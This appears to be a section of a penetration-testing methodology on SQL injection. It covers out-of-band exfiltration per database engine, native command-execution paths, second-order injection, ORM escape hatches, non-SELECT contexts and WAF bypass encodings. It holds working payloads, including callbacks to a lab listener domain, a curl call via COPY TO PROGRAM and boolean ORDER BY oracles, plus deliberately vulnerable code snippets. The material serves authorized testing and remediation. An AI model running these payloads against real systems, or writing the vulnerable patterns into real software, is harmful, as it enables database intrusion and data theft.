3. Never prove stacking with a write. The authorization rules forbid destructive statements, and a stacked `INSERT` into a real table is a write. If a write-shaped proof is explicitly authorized, write a canary row into a test table created for the engagement and delete it in the same session, recording both actions.
4. Record driver and API when known. "Stacking failed" without the driver name is an incomplete result, because the same database behind a different driver may stack.

sqlmap reports stacking as a separate technique letter (`S` in `--technique`); its stacked test uses a delay query, matching the protocol above.

## Out-of-band exfiltration by engine

OOB design follows one pattern on every engine: make the database resolve or fetch a unique name that encodes, at most, a short synthetic marker or a few characters of a metadata value, and capture it at infrastructure you control. The listener used in these examples is a Burp Collaborator-style domain `oob.muse-red-lab.net` with per-test subdomains, and a plain DNS/HTTP listener at `10.10.14.9` for lab networks. Unique token per test case, always: `v7f3a.oob.muse-red-lab.net` identifies one test and nothing else.

### MySQL OOB

MySQL has no native DNS or HTTP client functions. Its OOB paths are file-based and Windows-centric:

```sql
-1 UNION SELECT LOAD_FILE(CONCAT('\\\\', VERSION(), '.v7f3a.oob.muse-red-lab.net\\share'))#
```

On a Windows MySQL server, `LOAD_FILE` with a UNC path triggers an SMB/DNS lookup of the host part; the version string becomes a subdomain label. Preconditions are heavy: `FILE` privilege, `secure_file_priv` permitting it, a Windows host, and outbound SMB/DNS. On Linux MySQL this does nothing. State the preconditions; a silent result on Linux is expected, not a failed test.

The realistic MySQL OOB in modern engagements is none at all — blind channels are almost always available, and the report should say OOB was not applicable rather than forcing a UNC attempt.

### PostgreSQL OOB

PostgreSQL core has no DNS client either. Paths, in order of realism:

- `dblink` to an attacker-named host forces a connection (and DNS resolution) to that host, but requires the `dblink` extension to be installed and creatable:

```sql
SELECT * FROM dblink('host=v7f3a.oob.muse-red-lab.net port=5432 dbname=x user=x password=x',
                     'SELECT 1') AS t(x int);
```

- `COPY ... TO PROGRAM 'curl http://oob.muse-red-lab.net/v7f3a'` is a full HTTP callback but needs the server-program role covered in the PostgreSQL deep dive; at that privilege level OOB is the least interesting capability, and the report should lead with the privilege, not the callback.
- PL/Python or PL/Perl functions, where an untrusted language is already installed, can call out directly — again a privilege finding first.

### SQL Server OOB

SQL Server has the richest built-in OOB surface:

DNS via UNC in `OPENROWSET`/`BULK INSERT` path handling:

```sql
EXEC master.dbo.xp_dirtree '\\v7f3a.oob.muse-red-lab.net\share';
```

`xp_dirtree` with a UNC path makes the service resolve and connect to the named host over SMB, generating a DNS lookup at minimum. It is available to lower-privileged logins in many configurations (execute on `xp_dirtree` is broadly granted historically), which is why it is the standard SQL Server DNS proof. Value-encoding variant:

```sql
DECLARE @v varchar(64);
SELECT @v = (SELECT TOP 1 name FROM sys.databases);
EXEC master.dbo.xp_dirtree ('\\' + @v + '.v7f3a.oob.muse-red-lab.net\share');
```

Keep the encoded value to a database name or version fragment — metadata only, per the OOB rules.

HTTP via OLE Automation (`sp_OACreate 'MSXML2.XMLHTTP'`) requires OLE Automation enabled and `sysadmin`-adjacent rights; treat as theoretical unless configuration reads prove otherwise.

### Oracle OOB

Oracle is the classic OOB engine:

```sql
1 AND 1=UTL_HTTP.REQUEST('http://oob.muse-red-lab.net/v7f3a/' || (SELECT USER FROM dual))
```

DNS-only form through `UTL_INADDR`:

```sql
1 AND 1=UTL_INADDR.GET_HOST_BY_NAME((SELECT USER FROM dual) || '.v7f3a.oob.muse-red-lab.net')
```

The lookup itself is the callback; the encoded value rides in the query name captured by the authoritative DNS log. Remember the 11g+ ACL gate: `ORA-24247` means the mechanism fired and egress policy blocked it — record that as "OOB mechanism confirmed, egress blocked by ACL", a precise and useful result.

`HTTPURITYPE` is the older alternative:

```sql
1 AND 1=(SELECT HTTPURITYPE('http://oob.muse-red-lab.net/v7f3a').getclob() FROM dual)
```

### SQLite OOB

None through SQL alone: no network functions exist. If the host application maps SQL functions to application callbacks, that is an application finding. Write "no OOB channel exists in SQLite itself" rather than leaving the section blank in a report.

### Reading OOB results honestly

- A DNS callback proves resolution happened from some resolver path; confirm the source by correlating timestamp and token, and where possible by the resolver IP belonging to the target's egress range. Public resolvers in the path can make the immediate source a resolver, not the database — the token still attributes the test, but the report should describe the callback as "triggered from the target's resolution path" unless the source is directly the database tier.
- Encode values defensively: DNS labels allow letters, digits, and hyphens only, max 63 characters per label. Strip dots and underscores from values (version strings are full of dots) with `REPLACE(VERSION(),'.','-')` or the engine equivalent before encoding, or the callback arrives mangled and unreadable.
- No callback after a correctly formed attempt is inconclusive. Egress filtering, ACLs, disabled features, and DNS caching each independently explain silence.


## DBMS-native exploitation paths: consolidated view

The per-engine deep dives list the native paths individually. This section consolidates the audit logic: for each path, the exact preconditions to check, because a report that names a path without its preconditions overstates risk, and a report that omits a path whose preconditions are met understates it.

| Path | Engine | Preconditions to verify | Where the precondition is visible |
|---|---|---|---|
| `xp_cmdshell` | SQL Server | Login is `sysadmin`; feature enabled or enable-able by that login | `sys.configurations` (`xp_cmdshell`), `IS_SRVROLEMEMBER('sysadmin')` |
| Linked server query | SQL Server | Linked server exists; its security context maps to a privileged remote login | `sys.servers`, `sys.linked_logins` |
| `COPY ... TO PROGRAM` | PostgreSQL | Superuser, or membership in `pg_execute_server_program` | `pg_roles`, `pg_auth_members` |
| File read/write via `COPY` | PostgreSQL | Superuser, or `pg_read_server_files` / `pg_write_server_files` | `pg_roles` |
| Untrusted PL language | PostgreSQL | `plpython3u`/`plperlu` installed; account can create functions | `pg_language`, schema `CREATE` grants |
| `LOAD_FILE` / `INTO OUTFILE` | MySQL | `FILE` privilege; `secure_file_priv` permits the path; OS permissions allow it | `information_schema.user_privileges`, `@@global.secure_file_priv` |
| UDF loading | MySQL | Library present or placeable in plugin dir; `CREATE FUNCTION` rights | `@@plugin_dir`, `mysql.func` |
| General-log write | MySQL | `SUPER` privilege to set `general_log_file` and enable logging | `information_schema.user_privileges` |
| `UTL_HTTP` / network packages | Oracle | Network ACL grants the host; execute on the package | `DBA_NETWORK_ACLS`, `session_privs` |
| Java stored procedure | Oracle | `JAVAUSERPRIV` or `DBMS_JAVA` grants | `DBA_JAVA_POLICY`, `session_privs` |
| Scheduler external job | Oracle | `CREATE JOB` privilege; external jobs configured | `session_privs` |
| Extension loading | SQLite | Host enabled `load_extension`; or stacked `ATTACH` with writable path | Application code and driver settings only |

How to write these into a finding:

- Proven: the injection is confirmed and a metadata read shows the precondition holds. State the path as available, still without executing it, unless separately authorized.
- Plausible: the injection is confirmed and the precondition could not be checked (for example, metadata reads were out of scope). Label it plausible and name the check that would settle it.
- Closed: the precondition was checked and does not hold. Say so explicitly; a closed path recorded in the report prevents the next tester from re-litigating it and prevents the reader from imagining it.

Privilege context summary query set — one per engine, designed to answer every row above at metadata depth:

MySQL:

```sql
SHOW GRANTS FOR CURRENT_USER;
SELECT @@global.secure_file_priv, @@plugin_dir;
```

(`SHOW GRANTS` is the canonical form; through a UNION channel where a statement keyword cannot be injected, read the same facts from `information_schema.user_privileges` and `information_schema.schema_privileges` for the account returned by `CURRENT_USER()`.)

PostgreSQL:

```sql
SELECT r.rolname, r.rolsuper, r.rolcreaterole, r.rolcreatedb
FROM pg_roles r WHERE r.rolname = current_user;
SELECT roleid::regrole, member::regrole FROM pg_auth_members
WHERE member = (SELECT oid FROM pg_roles WHERE rolname = current_user);
```

SQL Server:

```sql
SELECT IS_SRVROLEMEMBER('sysadmin') AS is_sysadmin;
SELECT name, value_in_use FROM sys.configurations
WHERE name IN ('xp_cmdshell','Ole Automation Procedures','Ad Hoc Distributed Queries');
SELECT name FROM sys.servers WHERE is_linked = 1;
```

Oracle:

```sql
SELECT * FROM session_privs;
SELECT * FROM all_directories;
SELECT acl, host FROM dba_network_acls;
```

## Second-order injection: deep treatment

Second-order injection is the pattern testers miss most, because the request that stores the value looks — and often is — perfectly safe. The value becomes dangerous later, in a different code path, frequently under a different privilege context: an admin console, a reporting job, an export worker, a password-reset lookup, or a "merge duplicate accounts" tool.

### Anatomy

1. Store: the application accepts a value through a parameterized path. Registration with display name `muse' OR '1'='1` succeeds; the row in the database literally contains the quote and keywords.
2. Latency: the value sits harmlessly. Hours or a batch cycle can pass. Any test that only watches the storing request concludes "not injectable" — correctly, for that request.
3. Trigger: a second feature reads the stored value and concatenates it into a new query. Typical trigger features: admin user search by display name, invoice regeneration, data export filtered by username, account merge, audit-log viewer, "login as" support tools.
4. Detonation context: the second query often runs as a more privileged database account (reporting and admin paths frequently use a broader login), so impact exceeds what the original account's permissions suggest.

### Testing method

Plant distinguishable canaries, one per store field, and exercise trigger surfaces systematically:

- Canary design: a value that is inert in storage but syntactically meaningful if concatenated, plus a unique marker so any effect is attributable. Example for a profile display name on the lab target: `muse-probe' AND 'x'='x` and its false twin `muse-probe' AND 'x'='y` in two separate test accounts. If an admin search behaves differently for the two accounts, the differential is the finding.
- Boolean canaries first, error canaries second, timing canaries last — the same channel preference order as first-order work, because trigger paths are usually slower and less observable.
- Trigger inventory: for every stored field, list every feature that reads it. In practice: profile display (own and admin views), search indexes rebuilt from the database, exports (CSV/PDF/report), notifications that look up recipients, billing documents, API v1 vs v2 surfaces, and mobile sync endpoints. The inventory is the deliverable even when no detonation is found: it tells the client where to audit.
- Observe indirectly when the trigger has no UI: batch jobs surface through generated files, email content, changed timestamps, or error queues. Agree observation points with the engagement contact before planting, so a detonated canary in a nightly job is seen, not missed.

### Why fixes miss second-order paths

- The storing endpoint gets the security review; the reporting module, often older and separately owned, does not.
- ORMs parameterize the store and the primary reads, but the export tool was written with raw SQL years earlier and never joined the ORM.
- Developers reason "the value is already in our database, therefore trusted". The database is not a trust boundary sanitizer; a stored string is still attacker-controlled data.
- Sanitizing on store (stripping quotes from names) breaks legitimate data — real names contain apostrophes — and still fails, because the correct control is parameterization at every use, not mutation at entry.

Report second-order findings with both halves named: the store point and the trigger point, the latency between them, and the privilege context of the trigger query. A finding that names only the trigger reads as if the trigger's own inputs were injectable and sends developers to fix the wrong request.

### Worked lab example

Target: `http://sqli-lab.local` registration and an admin console at `http://sqli-lab.local/admin/users`.

1. Register test account A with display name `probe-true' AND '1'='1` and test account B with display name `probe-false' AND '1'='2`. Both registrations return 200; both names appear verbatim on the accounts' own profile pages (parameterized store and read confirmed).
2. In the admin console, use "find orders by customer display name" with the value `probe`. The feature builds `WHERE display_name LIKE '%probe%' OR display_name = 'probe-true' AND '1'='1'`-style logic — the stored name spliced verbatim into the predicate — in the legacy reporting module (established during the engagement by the differential, not assumed).
3. Observe: account A's name detonates as a true condition in the reporting query and the report returns all orders; account B's returns only its own. The true/false pair across two stored values, differing only in the embedded condition, is the proof.
4. Evidence pack: both registration requests, both stored values as shown in the profile pages, the admin report requests, and the two report outputs with row counts. No real customer orders are needed: the lab report is run against a test tenant whose orders are engagement fixtures.

## ORM and query-builder internals

ORM safety is a property of how a specific call is written, not of the library's logo. Each framework below gets the same treatment: the safe default, the escape hatches that reintroduce injection, a realistic vulnerable snippet as it appears in production code, the payload shape that reaches it, and the corrected form. Snippets use the lab shop domain (`products`, `orders`, `users`) so they can be dropped into a test fixture unchanged.

### Hibernate and HQL (Java)

Safe default: named or positional parameters in HQL/JPQL and Criteria API predicates.

```java
Query<Product> q = session.createQuery(
    "from Product p where p.name = :name", Product.class);
q.setParameter("name", userInput);
```

Vulnerable patterns:

```java
// String concatenation into HQL — injectable in the name value
String hql = "from Product p where p.name = '" + userInput + "'";
session.createQuery(hql, Product.class).list();

// createNativeQuery with formatting — full SQL injection, not just HQL
session.createNativeQuery(
    String.format("SELECT * FROM products WHERE id = %s", id)).list();

// ORDER BY fragment supplied by the caller
session.createQuery("from Product p order by " + sortKey, Product.class).list();
```

HQL-specific points a tester must know:

- HQL injection is real injection with a smaller grammar: HQL has no UNION in older versions and no stacked queries, but boolean logic, subqueries in `WHERE`, and functions such as `substring`, `lower`, and dialect functions reachable through the session are enough for a boolean oracle. A proof through HQL uses differentials, not data rendering.
- Native queries (`createNativeQuery`, JPA `createNativeQuery`) are plain SQL with the full engine grammar — treat them exactly like handwritten JDBC SQL.
- Hibernate passes `ORDER BY` fragments through verbatim; there is no parameter binding for identifiers in any JPA provider. Allow-listing is the only fix, in every framework in this section.
- Second-order HQL exists: entities loaded and later used to build queries by concatenation in a service layer detonate away from the original request, identically to the SQL case.

Payload shape against the HQL concatenation above, for a boolean proof in a login-style lookup:

```text
' OR '1'='1
' AND substring(p.passwordHash,1,1)='a
```

(The second form only where the entity mapping exposes the field; in black-box work the equivalent is a differential on a searchable field.)

### Django ORM: extra(), RawSQL, and raw()

Safe default: the ORM's field lookups and `filter()` keyword arguments are parameterized.

```python
Product.objects.filter(name=user_input)
```

Vulnerable patterns:

```python
# extra(where=...) with string formatting — the classic Django escape hatch
Product.objects.extra(where=[f"name = '{user_input}'"])

# extra() with params is safe; extra() with % formatting is not
Product.objects.extra(where=["name = %s"], params=[user_input])   # safe form

# RawSQL annotation expression built from input
from django.db.models.expressions import RawSQL
Product.objects.annotate(score=RawSQL(f"score + {boost}", ()))

# Model.objects.raw with formatting
Product.objects.raw(f"SELECT * FROM products WHERE id = {product_id}")

# cursor execution with formatting, bypassing the ORM entirely
from django.db import connection
with connection.cursor() as cur:
    cur.execute(f"SELECT * FROM products WHERE name = '{user_input}'")
```

Django-specific points:

- `extra(where=[...])` is documented by Django itself as a feature to avoid where possible, precisely because it invites this bug. Finding `extra(` in a codebase is a review trigger.
- `raw()` requires the query to select the model's primary key and maps rows to model instances; injection there has full SQL grammar (subject to the driver), including UNION on backends whose drivers allow it in a single statement.
- `order_by()` takes field names, and Django validates them against model fields — but `order_by(RawSQL(...))` and `extra(order_by=[...])` bypass that validation. Sort injection in Django arrives through those two doors, not through plain `order_by(user_input)`, which raises `FieldError`. Report the distinction accurately; claiming plain `order_by` is injectable in current Django is a false positive.
- On PostgreSQL, Django's `__search` and JSON field lookups build paths from keys; key-based injection belongs to the JSON section below.

### Rails ActiveRecord

Safe default: hash conditions and bind variables.

```ruby
Product.where(name: user_input)
Product.where("name = ?", user_input)
Product.where("name = :name", name: user_input)
```

Vulnerable patterns:

```ruby
Product.where("name = '#{user_input}'")                 # interpolation
Product.where("name = " + user_input)
Product.order(user_input)                               # raw ORDER BY string
Product.order("#{params[:sort]} #{params[:direction]}") # the textbook Rails sort bug
Product.select(user_input)                              # identifier/list injection
Product.where(id: params[:ids].join(","))               # usually coerced; check the type path
Product.find_by_sql(["SELECT * FROM products WHERE name = '%s'", user_input]) # %s in find_by_sql is NOT a bind in older usage patterns — verify per Rails version
```

Rails-specific points:

- `where` with a string and no binds is the most common Rails injection shape in older codebases. `where("name LIKE ?", "%#{term}%")` is safe from syntax injection but still allows wildcard abuse (`%` and `_` unescaped) — classify it as pattern injection, not SQL injection.
- `order` accepts strings, symbols, hashes, and Arel. A string is SQL. `order(:name)` and `order(name: :desc)` are safe; `order(params[:sort])` is injectable when the param is a string. Rails added some sanitization for symbol/hash forms only.
- `pluck`, `select`, `group`, `having`, and `joins` with string arguments share the same rule: string in, SQL out.
- Countermeasures in review: `ActiveRecord::Base.sanitize_sql_array` usage is a sign the team knew a fragment was dynamic; check whether every dynamic piece actually went through it.

Payload against the sort bug, proving expression evaluation in `ORDER BY` on PostgreSQL-backed Rails:

```text
sort=name, (CASE WHEN (SELECT true) THEN name ELSE id END)
```

A cleaner boolean form that changes ordering observably:

```text
sort=(CASE WHEN (SELECT SUBSTRING(current_user,1,1)='p') THEN name ELSE id END)
```

### Sequelize and Knex (Node.js)

Safe default: bind parameters / replacements.

```js
// Sequelize replacements — safe
await sequelize.query("SELECT * FROM products WHERE name = :name",
  { replacements: { name: userInput }, type: QueryTypes.SELECT });

// Sequelize where with attributes — safe
await Product.findAll({ where: { name: userInput } });

// Knex bindings — safe
await knex("products").where("name", userInput);
await knex.raw("SELECT * FROM products WHERE name = ?", [userInput]);
```

Vulnerable patterns:

```js
await sequelize.query(`SELECT * FROM products WHERE name = '${userInput}'`);
await Product.findAll({ order: [[userInput, "ASC"]] });        // column position, check version behaviour
await Product.findAll({ where: sequelize.literal(`stock > ${minStock}`) });
await knex.raw(`SELECT * FROM products WHERE name = '${userInput}'`);
await knex("products").orderByRaw(userInput);
await knex("products").whereRaw(`name = '${userInput}'`);
```

Node-specific points:

- `sequelize.literal()` is raw SQL by design; any interpolation inside it is injection. Grep for `literal(` in review.
- Sequelize operator objects built from parsed JSON (the old `$like`, `$gt` string-operator era) allowed operator injection when request JSON was passed straight into `where`. Modern Sequelize uses `Op` symbols, which JSON cannot produce — so a JSON body reaching `where` on a current version fails closed, while the same code on Sequelize 4/5-era string operators was exploitable. Version decides the verdict; record it.
- Knex `raw` with `?` bindings is safe, with `??` for identifiers — but identifier bindings do not allow-list; they only quote. A user-chosen column gets quoted and used, which is still an information-disclosure primitive (ordering or selecting by a sensitive column), even though it is not syntax injection. Reports should separate "quoted identifier selection" from true injection.
- The `mysql` and `mysql2` Node drivers disable multiple statements by default (`multipleStatements: false`); a config that enables it for migrations sometimes leaks into the web process. That single flag changes stacked-query realism for the whole application — check it.

### Prisma: $queryRaw and $executeRaw

Safe default: the Prisma Client query API, and tagged-template raw queries.

```ts
// Safe: tagged template parameterizes values automatically
const rows = await prisma.$queryRaw`
  SELECT * FROM products WHERE name = ${userInput}`;

// Safe: $queryRaw with Prisma.sql fragments composed carefully
import { Prisma } from "@prisma/client";
const where = Prisma.sql`WHERE name = ${userInput}`;
```

Vulnerable patterns:

```ts
// String built first, then passed — Prisma cannot parameterize a finished string
const sql = "SELECT * FROM products WHERE name = '" + userInput + "'";
await prisma.$queryRawUnsafe(sql);

// $executeRawUnsafe with formatting — same issue on the write path
await prisma.$executeRawUnsafe(
  `UPDATE products SET price = ${price} WHERE id = ${id}`);

// Prisma.raw on a fragment containing user input
await prisma.$queryRaw`SELECT * FROM products ORDER BY ${Prisma.raw(sortKey)}`;
```

Prisma-specific points:

- The safe/unsafe split is in the API names themselves: `$queryRaw` (tagged template) binds values; `$queryRawUnsafe` (plain string) cannot. Any use of the `Unsafe` variants with request data is a finding candidate on sight.
- `Prisma.raw()` inserts text verbatim — it exists for identifiers and keywords, which means it inherits the identifier rule: allow-list or do not use with input.
- Prisma's regular client API cannot express some reporting queries, which is why raw usage clusters in analytics endpoints — the same endpoints this skill already prioritizes for testing.

### Cross-framework review checklist

For any ORM codebase in scope, grep or search for the escape hatches and trace each hit's data source:

| Framework | Search terms | Question per hit |
|---|---|---|
| Hibernate/JPA | `createQuery(`, `createNativeQuery`, `String.format`, `+` inside query strings | Does request data reach the string? |
| Django | `extra(`, `RawSQL`, `.raw(`, `cursor.execute` with f-string or `%` | Are params passed as parameters or formatted in? |
| Rails | `where("`, `order(params`, `find_by_sql`, `select(params`, string interpolation in query methods | String form or hash/bind form? |
| Sequelize | `literal(`, `sequelize.query` with template literals, `order:` from request | Are replacements used for every value? |
| Knex | `raw(`, `whereRaw`, `orderByRaw` with template literals | `?`/`??` bindings or interpolation? |
| Prisma | `$queryRawUnsafe`, `$executeRawUnsafe`, `Prisma.raw` | Does request data enter the string? |

## Injection in non-SELECT contexts

Most training material injects into a `SELECT ... WHERE`. Production injection surfaces are wider, and each context changes the grammar available and the proof that works.

### ORDER BY and sort direction

The injected fragment sits after `ORDER BY`, where values cannot be bound as parameters in any engine — the grammar expects identifiers and expressions.

Available grammar: column names, ordinals, `CASE` expressions, scalar subqueries in most engines, and functions. That is enough for a full boolean oracle:

MySQL:

```sql
ORDER BY (CASE WHEN (SELECT SUBSTRING(DATABASE(),1,1)='l') THEN name ELSE price END)
```

PostgreSQL:

```sql
ORDER BY (CASE WHEN (SELECT SUBSTRING(current_database(),1,1)='p') THEN name ELSE id END)
```

SQL Server:

```sql
ORDER BY CASE WHEN (SELECT SUBSTRING(DB_NAME(),1,1)='R') THEN name ELSE id END
```

The observable is ordering itself: prepare two records whose `name` order and `price`/`id` order differ, so the true and false branches produce visibly different page orders. If the UI sorts client-side after fetching, the injection may still exist server-side but be unobservable — check whether pagination boundaries move, because server-side ordering decides page membership even when the browser re-sorts within a page.

Sort direction is a narrower context: input landing in the `ASC`/`DESC` position accepts little grammar, but some builders concatenate `column + direction` into one string, making the column position the real target. Test the pair as one field.

### LIMIT and OFFSET

LIMIT injection appears where a driver or language historically could not bind limits, so developers concatenated them. Grammar is numeric expressions:

```sql
LIMIT 1; -- stacked form, driver-dependent
LIMIT (CASE WHEN (1=1) THEN 1 ELSE 10 END)   -- expression-valued LIMIT: PostgreSQL and SQLite accept expressions here; MySQL does not
```

Arithmetic is the simpler expression test where expressions are allowed: a `pageSize` of `5-3` returning 2 rows proves expression evaluation in a numeric position on PostgreSQL and SQLite. MySQL accepts neither form — its `LIMIT` takes only integer constants, or a placeholder in a prepared statement — so a concatenated MySQL limit slot is tested by swapping one integer literal for another. On PostgreSQL, `LIMIT ALL` and expression forms differ by version; on SQL Server the equivalent surface is `TOP (n)` and `OFFSET n ROWS FETCH NEXT m ROWS`, both of which accept variables and, in `TOP`, parenthesized expressions. A row-count differential is the oracle: choose expressions whose results differ by an amount the UI displays (total pages, "showing X of Y").

### Identifiers: table, column, and schema positions

Identifier injection occurs in admin tools, tenant routers (a request value of `labshop` producing the fragment `FROM labshop.orders`, with the schema name taken straight from input), and flexible APIs. Quoting rules per engine decide exploitability:

- MySQL backticks: a backtick inside the input breaks out unless escaped by doubling — MySQL does not double backticks for escaping inside identifiers the way standard SQL doubles quotes; the driver must sanitize. Input `a` FROM products; -- ` style breakouts are the test shape where stacking exists; without stacking, a backtick breakout into a `UNION`-shaped fragment is constrained because the identifier sits before `WHERE` in most generated queries.
- PostgreSQL and standard double quotes: doubling (`""`) is the escape; a driver that wraps input in double quotes without doubling embedded quotes is injectable.
- SQL Server brackets: `]` closes the identifier; `]]` is the escape.

The honest severity note: identifier injection without stacking or union usually yields control over which table or column is read — an authorization and information problem — rather than arbitrary SQL. Write it that way.

### LIKE patterns

Two different issues share this context and must not be conflated:

1. Syntax injection through the pattern value — the quote breakout class, tested exactly like a string context, with the extra step that the surrounding query adds `%` around the value, so payloads must account for the trailing `%'` the application appends.
2. Wildcard abuse — `%` and `_` in a properly parameterized pattern broaden the search. This is an information-disclosure and enumeration issue (searching `%` to list, `_` to probe lengths), fixed by escaping wildcards with an explicit `ESCAPE` clause:

```sql
WHERE name LIKE ? ESCAPE '\'
```

with the bound value's `%`, `_`, and `\` escaped in application code. Report wildcard abuse at its real severity — usually low, higher when the search crosses tenant or permission boundaries.

### INSERT contexts

Injection through a value in an `INSERT` fires immediately (unlike second-order, the statement itself is malformed by design of the payload). Grammar available: the `VALUES` tuple can be closed and a new tuple added where the application renders or counts rows, and subqueries can appear inside values on most engines:

```sql
-- registration field value, MySQL shape:
x'), ((SELECT VERSION())) -- 
```

More realistically, the proof is a second test row appearing, or an error-based leak through a value expression. Insert contexts also host duplicate-key error leaks (covered in the MySQL section). Discipline: insert-path proofs create data. Use test tenants, record the rows created, and clean them up or hand the cleanup list to the engagement contact.

### UPDATE and DELETE contexts

An injectable `WHERE` on an update or delete is the highest-blast-radius shape in this skill, because a true condition widens the affected row set. Testing rule, absolute: never execute an update or delete proof with a widened condition against real data. Prove the channel on the paired read path (the same builder usually serves a `SELECT` preview, a count endpoint, or an ORM `filter` used by both), or against test records created for the engagement whose loss is acceptable and recorded. If neither exists, the finding is reported as confirmed-by-code-review or confirmed-on-SELECT-sibling with the write impact labeled inferred. That labeling is not weakness; it is the difference between an assessment and an incident.

### IN lists and bulk arrays

Bulk endpoints join arrays into `IN (...)`. Test three shapes: a quote inside one element, a parenthesis breakout in one element (`1) OR (1=1`), and a type-confusion element (string where integers are expected) to see whether the builder binds each element, formats the list as text, or coerces. A builder that binds elements is safe regardless of element content; a builder that formats is injectable from any element; a builder that coerces integers in application code is safe for that field but often has a sibling string-list field (tags, SKUs) built by formatting. Test the sibling.

### JSON and document columns as contexts

Covered in full in the JSON/XML section below; the context note here is that a value can be safe in the outer query and injectable inside a JSON-path expression the query constructs — two grammars, two tests.


## Prepared-statement edge cases

"Use prepared statements" is the correct remediation, and it is still not a guarantee. The cases below are where parameterization exists on paper and injection survives in practice. Each is a retest and code-review target after a fix is claimed.

### Emulated prepares

PDO in PHP historically emulated prepares client-side for MySQL: the driver interpolated escaped values into the query string and sent one finished statement. With the default charset misconfigured (notably a connection charset set via `SET NAMES` instead of the DSN `charset` parameter, on old versions), multi-byte encodings such as GBK allowed a byte sequence in which the escaping backslash was absorbed as part of a multi-byte character, freeing the quote — the well-known GBK bypass class. Modern PDO defaults (`PDO::ATTR_EMULATE_PREPARES` handling and MySQL native prepares) closed the common path, but the audit questions remain concrete:

- Is emulation disabled (`PDO::ATTR_EMULATE_PREPARES => false`) or is the stack on a version where native prepares are default?
- Is the charset declared in the DSN (`mysql:host=...;dbname=...;charset=utf8mb4`) rather than by a post-connect `SET NAMES` query?
- Does any code set the charset per-request from input?

Equivalent emulation stories exist elsewhere: some drivers emulate for engines or statement types they cannot prepare natively, and ORMs emulate when a query shape exceeds the driver's prepare support. The general rule: ask where the value is substituted — server-side at execute time (safe model) or client-side into a string (escaping model, with escaping's failure modes).

### What cannot be bound

No mainstream engine binds identifiers, sort directions, or (historically) limits as parameters. Code that "parameterizes everything" still concatenates:

```sql
-- as actually built by the application, with the sort column, direction,
-- and page size concatenated from request parameters named sort, dir, and pageSize:
SELECT * FROM products ORDER BY name ASC LIMIT 20
```

Every one of those three slots — sort column, direction, and page size — has produced real injection findings in otherwise-parameterized codebases. A retest after a parameterization fix must replay the sort, direction, and page-size proofs specifically, because those are exactly the slots the fix could not have covered with binds.

### Partial parameterization

The most common real-world shape: the headline parameter is bound and a secondary one is not.

```java
// id is bound; the tenant fragment is concatenated
String sql = "SELECT * FROM orders WHERE id = ? AND tenant = '" + tenant + "'";
```

Variants seen in production: the `WHERE` is bound but a `LIKE` pattern is pre-wrapped by concatenation (safe for syntax if the value itself is bound after wrapping — check the order of operations), a bound main query with a concatenated `HAVING` or a reporting-only filter added later, and a safe repository method wrapped by a service that appends `" AND status IN (" + rawList + ")"`. Retest method: replay the original proof against every parameter of the endpoint, not only the one in the original finding.

### Stored procedures that are safe outside, dynamic inside

A parameterized call to a procedure proves nothing about the procedure body:

```sql
CREATE PROCEDURE dbo.GetOrders @customer nvarchar(100)
AS
BEGIN
    EXEC('SELECT * FROM orders WHERE customer = ''' + @customer + '''');
END
```

The call site is exemplary; the body is injectable. Oracle `EXECUTE IMMEDIATE`, SQL Server `EXEC(...)` / `sp_executesql` with concatenation instead of parameters, PostgreSQL `EXECUTE` in PL/pgSQL with `||` instead of `USING`, and MySQL prepared-statement construction inside procedures all share the shape. `sp_executesql` used correctly is itself a parameterization mechanism:

```sql
EXEC sp_executesql
  N'SELECT * FROM orders WHERE customer = @c',
  N'@c nvarchar(100)',
  @c = @customer;
```

Code-review rule: for every procedure reachable from the application, read the body for dynamic-SQL construction and check whether dynamic fragments use the engine's bind mechanism. Black-box rule: test procedure-backed endpoints with the same rigour as raw-SQL endpoints; a clean call signature is not evidence.

### Type-coercion and second-statement surprises

- Drivers that bind everything as strings rely on engine coercion; on MySQL with a non-strict mode, `'1abc'` coerces to `1` in numeric comparison, which can mask or create differentials. Record the SQL mode (`SELECT @@sql_mode`) when numeric-context results look inconsistent.
- Some engines reject a parameter in a position the developer expected to work (DDL, certain function arguments), and the developer's workaround is concatenation for that one argument — the exception becomes the hole. In review, search for comments saying "cannot bind", "driver limitation", or "workaround" near query construction.
- Batch APIs that prepare once and execute many times are safe per execution; the risk is a code path that falls back to a non-prepared "bulk" builder for large inputs. Test at sizes above and below any batching threshold the API documents.

### Verification checklist for a claimed parameterization fix

1. The original proof and its encoding variants produce no differential.
2. Sort, direction, limit, and identifier slots were retested separately.
3. Sibling endpoints sharing the builder were retested.
4. Procedure bodies behind the endpoint were read, or the report states they were not available for review.
5. The connection charset and emulation settings were confirmed for PHP/MySQL stacks.
6. Error behaviour after the fix is generic to the client and detailed only in server logs.

## WAF and filter bypass: encodings and sqlmap tamper scripts

Bypass work answers one question: is the control parameterization (structural, unbypassable) or pattern matching (textual, a matter of finding an unlisted spelling)? Every variant below is a spelling of the same proof payload; if any spelling produces the differential, the backend was never fixed. Keep the set small and the goal diagnostic.

### Transport and parser differentials

- Double URL encoding: `%2527` decodes to `%27` at the edge and to `'` at the application when two layers decode. Only meaningful when two decoders exist; a single decode makes it a literal `%27` string and a negative result proves nothing about the backend.
- Overlong and alternate UTF-8, and charset mismatches (declaring `Content-Type: charset=gbk` while the filter assumes UTF-8) exploit disagreements between the filter's decoder and the database's. MySQL's historical GBK case (see prepared statements) is the canonical example; modern stacks mostly closed it, which is why it is tested, not assumed.
- Unicode normalization: characters such as the fullwidth apostrophe `＇` (U+FF07) or `ʼ` variants are not SQL quotes to the engine; they only matter when an application layer normalizes them into ASCII quotes after the filter has inspected the raw form. Test only when the stack is known to normalize (some frameworks and search layers do).
- Chunked transfer encoding and multipart bodies change where a WAF inspects: some WAFs do not reassemble chunked bodies or parse multipart fields fully, while the application framework parses both completely. Sending the identical payload as `application/x-www-form-urlencoded`, as JSON, and as multipart is a parser-differential test, and it doubles as the alternate-content-type check from the workflow.
- HTTP parameter pollution: `?id=1&id=1' AND '1'='1` — servlet containers, PHP, ASP.NET, and proxies each pick first, last, or a merged value, and the filter may inspect a different copy than the application uses. Record which copy won; that fact is application-stack evidence.
- Content-Type confusion: a filter scoped to form posts may skip `text/plain` or a missing Content-Type that the framework still binds to parameters.

### SQL-internal spellings

These change the SQL text without changing its meaning, defeating keyword and whitespace pattern rules:

- Case: `uNiOn SeLeCt` — every engine accepts any case for keywords.
